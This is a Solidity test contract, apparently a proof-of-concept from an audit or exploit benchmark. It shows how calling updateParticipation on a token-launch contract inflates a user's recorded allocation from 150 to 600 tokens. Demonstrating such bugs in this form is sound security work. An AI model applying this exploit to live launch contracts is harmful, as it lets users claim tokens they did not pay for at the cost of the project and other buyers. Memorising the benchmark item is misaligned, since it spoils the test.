// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {
    CurrencyConfig,
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest
} from "../../src/Types.sol";

contract Exploit_175_L07_r3 is ExhibitHarness {
    bytes32 constant GROUP = keccak256("L07_GROUP");
    bytes32 constant USER_ID = keccak256("L07_USER");
    bytes32 constant PART1 = keccak256("L07_PART1");
    bytes32 constant PART2 = keccak256("L07_PART2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _participate();
        _update();

        uint256 userTokens = launch.getUserTokensByLaunchGroup(GROUP, USER_ID);
        assertEq(userTokens, 600 ether, "userTokenAmount should be inflated to 600");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 10 ether, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 ether,
            minTokenAmountPerUser: 50 ether,
            maxTokenAmountPerUser: 3000 ether,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: PART1,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 100 ether,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 ether);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 150 ether,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 500 ether);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
